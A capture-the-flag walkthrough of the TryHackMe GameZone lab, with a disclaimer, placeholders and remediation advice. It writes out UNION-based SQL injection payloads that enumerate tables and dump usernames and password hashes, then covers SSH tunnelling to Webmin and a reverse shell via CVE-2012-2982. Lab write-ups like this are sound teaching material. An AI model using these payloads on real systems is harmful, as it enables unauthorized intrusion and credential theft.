# GameZone — TryHackMe Walkthrough

A walkthrough of the **GameZone** room on TryHackMe, covering network reconnaissance, web directory enumeration, SQL injection authentication bypass, and UNION-based SQL injection to enumerate database tables and extract a password hash. The recovered credentials provide SSH access as `agent47`. The walkthrough then documents two privilege-escalation paths: abusing membership in the `lxd` group, and accessing an internally bound Webmin 1.580 service through SSH local port forwarding before exploiting CVE-2012-2982.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, hashes, callback addresses, and flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | GameZone |
| Difficulty | Easy |
| Operating System | Ubuntu 16.04.6 LTS (reported after SSH login) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80), Webmin (10000 on localhost) |
| Web Application | Game Zone Portal |
| Main Vulnerabilities | SQL injection, weak/recoverable password hash, LXD group privilege-escalation vector, Webmin 1.580 / CVE-2012-2982 |
| Initial Access | SQL injection → credential recovery → SSH as `agent47` |
| Privilege Escalation | LXD group (first route); Webmin exploit through SSH tunnel (alternative route) |
| Final Access | Root |

## Scope

The assessment covers the externally exposed SSH and HTTP services, the Game Zone login and game-review search functions, SQL injection and database enumeration, credential recovery, and local privilege escalation. The report contains two separate root-access demonstrations. The LXD path is shown first; the Webmin path is an alternative route that uses SSH port forwarding to reach a service bound to the target's localhost interface.

## Objectives

- Enumerate exposed ports and identify running services.
- Discover web directories and application endpoints.
- Test the login form for SQL injection authentication bypass.
- Identify the number of columns in the search query and the reflected output positions.
- Enumerate database tables and the `users` table columns.
- Extract and crack the `agent47` password hash.
- Establish SSH access and retrieve the user flag.
- Enumerate local privilege-escalation vectors and investigate LXD group membership.
- Identify the internal Webmin service on port `10000`.
- Forward the Webmin service through SSH and identify its version.
- Demonstrate the Webmin 1.580 CVE-2012-2982 exploit path and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Burp Suite` · `SQL Injection` · `UNION SELECT` · `information_schema` · `Hash Cracking` · `SSH` · `LinPEAS` · `LXD` · `SSH Local Port Forwarding` · `Webmin` · `CVE-2012-2982` · `Netcat`

## Attack Path

```text
Nmap reconnaissance
       |
       v
Gobuster web enumeration
       |
       v
SQL injection authentication bypass
       |
       v
Game Zone search SQL injection
       |
       v
UNION column discovery
       |
       v
Enumerate tables and users columns
       |
       v
Extract and crack agent47 hash
       |
       v
SSH access as agent47
       |
       +------------------------------+
       |                              |
       v                              v
LXD group enumeration           netstat / service review
       |                              |
       v                              v
LXD privilege path              Webmin on localhost:10000
       |                              |
       v                              v
Root flag                       SSH local port forwarding
                                      |
                                      v
                                Webmin 1.580
                                      |
                                      v
                                CVE-2012-2982
                                      |
                                      v
                                    Root
```

## Walkthrough

### 1. Network Reconnaissance

The initial Nmap scan identifies SSH on port `22` and HTTP on port `80`. The service fingerprint reports an Ubuntu-based target and Apache HTTP server.

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![GameZone evidence 01](assets/gamezone-stage-01.png)

### 2. Web Directory Enumeration

Use Gobuster to discover directories and files exposed by the web server. The report identifies `/images/` and `/server-status`.

```bash
gobuster dir -u http://<TARGET_IP>/ -w <WORDLIST_PATH>
```

![GameZone evidence 02](assets/gamezone-stage-02.png)

### 3. SQL Injection Authentication Bypass

Intercept the login request in Burp Suite and send it to Intruder. The report tests SQL injection payloads against the login parameters and checks URL-encoding behavior before launching the attack.

![GameZone evidence 03](assets/gamezone-stage-03.png)

![GameZone evidence 04](assets/gamezone-stage-04.png)

Start the Intruder attack. The successful response is an HTTP `302` redirect, which indicates that the authentication flow accepted the tested request and redirected the client.

![GameZone evidence 05](assets/gamezone-stage-05.png)

Send the request to Repeater and open the resulting session in a browser. The authenticated Game Zone portal is displayed with a game-review search field.

![GameZone evidence 06](assets/gamezone-stage-06.png)

![GameZone evidence 07](assets/gamezone-stage-07.png)

### 4. Identify SQL Injection in the Search Function

Submit a SQL injection test string through the search field. The application returns a SQL error, indicating that the search input is incorporated into a database query.

![GameZone evidence 08](assets/gamezone-stage-08.png)

Determine the number of columns returned by the original query by testing `NULL` values. A single `NULL` produces a column-count error:

```sql
' UNION SELECT NULL -- -
```

![GameZone evidence 09](assets/gamezone-stage-09.png)

The report then tests three `NULL` values, which no longer produces the same column-count error:

```sql
' UNION SELECT NULL,NULL,NULL -- -
```

![GameZone evidence 10](assets/gamezone-stage-10.png)

Replace the `NULL` values with numbers to identify which result columns are reflected by the page:

```sql
' UNION SELECT 1,2,3 -- -
```

![GameZone evidence 11](assets/gamezone-stage-11.png)

The report changes the second and third values to `5` and observes the reflected output. This confirms that the second and third positions can be used to display extracted information.

```sql
' UNION SELECT 1,5,5 -- -
```

![GameZone evidence 12](assets/gamezone-stage-12.png)

### 5. Enumerate Database Tables

Query `information_schema.tables` and return table names through the reflected second column:

```sql
' UNION SELECT 1,table_name,5 FROM information_schema.tables -- -
```

The result includes application tables such as `post` and `users`. The `users` table is selected for credential enumeration.

![GameZone evidence 13](assets/gamezone-stage-13.png)

![GameZone evidence 14](assets/gamezone-stage-14.png)

### 6. Enumerate the `users` Table and Extract Credentials

Query `information_schema.columns` to identify the columns in the `users` table:

```sql
' UNION SELECT 1,column_name,5 FROM information_schema.columns WHERE table_name='users'-- -
```

The report identifies the `username` and `pwd` fields.

![GameZone evidence 15](assets/gamezone-stage-15.png)

Use `group_concat()` to return the usernames and password hashes in a single result:

```sql
' UNION SELECT 1,group_concat(username,' ',pwd),5 FROM users-- -
```

The output contains the `agent47` username and its password hash.

![GameZone evidence 16](assets/gamezone-stage-16.png)

### 7. Crack the Password Hash

The report submits the extracted hash to a password-hash cracking service. The screenshot records the recovered result. Treat the recovered password as lab-only sensitive information and do not publish it in the README.

![GameZone evidence 17](assets/gamezone-stage-17.png)

### 8. SSH Initial Access

Use the recovered credentials to connect to the target over SSH:

```bash
ssh agent47@<TARGET_IP>
```

The report confirms a successful login as `agent47` on Ubuntu 16.04.6 LTS.

![GameZone evidence 18](assets/gamezone-stage-18.png)

### 9. Retrieve the User Flag

List the files in the user's home directory and read `user.txt`:

```bash
ls -la
cat user.txt
```

![GameZone evidence 19](assets/gamezone-stage-19.png)

### 10. Privilege Escalation Route One — LXD

The report uploads and runs LinPEAS to enumerate local privilege-escalation opportunities.

![GameZone evidence 20](assets/gamezone-stage-20.png)

LinPEAS highlights membership in the `lxd` group as a potential privilege-escalation vector. Confirm the current group membership:

```bash
id
groups
```

![GameZone evidence 21](assets/gamezone-stage-21.png)

The report follows the LXD privilege-escalation path and obtains a root context. This technique relies on the ability to control LXD and use a privileged container to access host resources; it should be assessed against the actual LXD configuration and permissions.

![GameZone evidence 22](assets/gamezone-stage-22.png)

The next screenshot shows the root filesystem and the contents of `/root/root.txt`, confirming root-level access through this path.

![GameZone evidence 23](assets/gamezone-stage-23.png)

### 11. Identify the Internal Webmin Service — Alternative Route

The report then documents a second route. Check the target's listening network sockets:

```bash
netstat -ano
```

The output shows a service listening on port `10000`, in addition to the previously identified services. The Webmin port is not exposed through the external Nmap scan, so the report uses SSH port forwarding to access it.

![GameZone evidence 24](assets/gamezone-stage-24.png)

### 12. SSH Local Port Forwarding

Create a local tunnel from the attacking machine to the target's loopback Webmin service:

```bash
ssh -L 10000:localhost:10000 agent47@<TARGET_IP>
```

With the SSH tunnel active, access the forwarded service locally:

```text
http://127.0.0.1:10000/
```

![GameZone evidence 25](assets/gamezone-stage-25.png)

The report confirms the forwarded service with a localhost scan and identifies Webmin version `1.580`.

```bash
nmap -sV -p 10000 127.0.0.1
```

![GameZone evidence 26](assets/gamezone-stage-26.png)

The Webmin login page is then accessed using the recovered lab credentials.

![GameZone evidence 27](assets/gamezone-stage-27.png)

The Webmin dashboard confirms the installed version as **1.580**.

![GameZone evidence 28](assets/gamezone-stage-28.png)

### 13. Exploit Webmin 1.580 — CVE-2012-2982

The report references the Webmin vulnerability proof of concept:

[John Hammond — CVE-2012-2982](https://github.com/JohnHammond/CVE-2012-2982)

The exploit is used against the forwarded Webmin service. Review the repository's usage instructions and confirm the arguments for the exact script version before running it.

### 14. Start the Listener and Run the Exploit

Start a Netcat listener on port `4444`:

```bash
nc -nvlp 4444
```

![GameZone evidence 29](assets/gamezone-stage-29.png)

Launch the CVE-2012-2982 proof of concept using the forwarded Webmin endpoint, the lab account, and the attacking machine's reachable callback address. The exact command-line syntax depends on the exploit version; use its documented usage rather than guessing parameters.

![GameZone evidence 30](assets/gamezone-stage-30.png)

The final screenshot shows the reverse-shell connection and verifies root access:

```bash
whoami
cat /root/root.txt
```

![GameZone evidence 31](assets/gamezone-stage-31.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| SQL injection in the login flow | High | Allows authentication logic to be manipulated |
| UNION-based SQL injection in the search function | Critical | Exposes database metadata and credential hashes |
| Weak/recoverable password hash | High | Enables recovery of an account password and SSH access |
| LXD group membership | Critical | May permit privileged container operations and host filesystem access |
| Outdated Webmin 1.580 service | High | Exposes an obsolete administrative service and known vulnerabilities |
| CVE-2012-2982 | Critical | Can allow privileged command execution in affected Webmin configurations |

## Remediation Recommendations

- Use parameterized queries and prepared statements for all database operations.
- Validate and constrain search and login inputs; never concatenate untrusted values into SQL statements.
- Apply least-privilege database permissions and prevent unnecessary access to schema metadata.
- Store passwords using a modern, slow password-hashing algorithm such as Argon2id or bcrypt with appropriate parameters.
- Enforce strong, unique credentials and multi-factor authentication where supported.
- Review group membership and remove users from `lxd` unless container administration is required.
- Restrict access to the LXD socket and privileged container-management operations.
- Upgrade Webmin to a supported, patched version and remove vulnerable legacy services.
- Bind administrative services to required interfaces only and protect them with network access controls.
- Monitor authentication activity, SQL errors, LXD operations, and administrative service access.

## References

- [TryHackMe — GameZone](https://tryhackme.com/room/gamezone)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LXD Documentation](https://documentation.ubuntu.com/lxd/)
- [John Hammond — CVE-2012-2982 Proof of Concept](https://github.com/JohnHammond/CVE-2012-2982)
- [NVD — CVE-2012-2982](https://nvd.nist.gov/vuln/detail/CVE-2012-2982)

---

*All 31 screenshots are embedded directly in this README using standard Markdown image syntax. Each screenshot is placed alongside the matching stage from the original DOCX, including the SQL injection progression, LXD path, SSH tunnel, Webmin discovery, listener, exploit, and final root shell. Commands and SQL payloads are copyable; environment-specific values use placeholders.*
